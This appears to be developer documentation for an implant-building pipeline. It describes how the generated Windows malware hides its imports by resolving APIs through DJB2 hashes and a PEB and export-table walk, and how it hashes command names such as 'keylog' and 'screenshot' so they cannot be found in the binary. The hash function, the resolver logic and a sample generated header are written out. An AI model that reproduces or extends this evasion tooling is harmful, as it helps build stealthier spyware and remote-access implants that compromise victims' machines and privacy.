---
tags: [grevikt, build-pipeline]
---

# API Hashing (`api_hashes.py`)

`backend/codegen/api_hashes.py`

When `obfuscation.api_hashing = true`, all Windows API calls are resolved at runtime by hash instead of importing them by name. This removes all imported function names from the PE's import table.

---

## Hash Algorithm

DJB2:

```python
def _djb2(name: str) -> int:
    h = 5381
    for c in name:
        h = ((h << 5) + h + ord(c)) & 0xFFFFFFFF
    return h
```

`compute_api_hashes()` returns a dict of all supported function names → hash values.

---

## Covered DLLs

| DLL | Key Functions |
|---|---|
| `kernel32.dll` | All standard process/file/thread/memory APIs |
| `ntdll.dll` | `NtAllocateVirtualMemory`, `NtProtectVirtualMemory`, NT syscalls |
| `user32.dll` | `MessageBoxA`, desktop/window functions |
| `advapi32.dll` | Registry, security, crypto base |
| `ws2_32.dll` | Winsock: `connect`, `recv`, `send`, `WSAStartup` |
| `winhttp.dll` | WinHTTP session/request functions |
| `wininet.dll` | WinInet fallback |
| `bcrypt.dll` | `BCryptGenRandom`, `BCryptEncrypt` |
| `crypt32.dll` | Certificate functions |
| `shell32.dll` | `ShellExecuteA`, path functions |
| And more... | `gdi32`, `winmm`, `netapi32`, `iphlpapi`, `secur32`, `ole32`, `oleaut32`, `wldap32` |

---

## Runtime Resolution

The generated `api_hash.h` provides the resolver:

```c
// Hash-walk the EAT (Export Address Table) of each loaded DLL
typedef FARPROC (*resolve_fn_t)(DWORD hash);

// At startup, the implant calls:
FARPROC _resolve(DWORD hash);
// which walks the PEB InMemoryOrderModuleList,
// finds each loaded DLL, hashes all export names,
// and returns the matching function pointer.
```

### PEB Walk

The resolver navigates:
```
PEB → Ldr → InMemoryOrderModuleList
  → each PLDR_DATA_TABLE_ENTRY
  → DllBase → PE Export Directory
  → hash each AddressOfNames[i]
  → if match: return AddressOfFunctions[AddressOfNameOrdinals[i]]
```

---

## CoVirt Integration

When `obfuscation.vm_protect = true`, command dispatch also uses hashing:

```python
ctx["cmd_hash_seed"] = _seed    # random DJB2 seed baked into binary
ctx["cmd_hashes"] = {           # command name → hash
    "screenshot": 0xABCDEF12,
    "keylog": 0x34567890,
    ...
}
```

The implant switches on `_djb2_seeded(cmd_str, seed)` instead of `strcmp`, making command strings invisible in the binary.

---

## Generated `api_hash.h`

```c
#define H_LoadLibraryA      0x8E4EC90C
#define H_GetProcAddress    0x7802F749
#define H_VirtualAlloc      0x97BC257
// ... all functions as #define constants

FARPROC _hresolve(DWORD hash);
// Usage in code:
typedef BOOL (WINAPI *pVirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);
pVirtualProtect _VirtualProtect = (pVirtualProtect)_hresolve(H_VirtualProtect);
_VirtualProtect(addr, size, PAGE_EXECUTE_READ, &old);
```
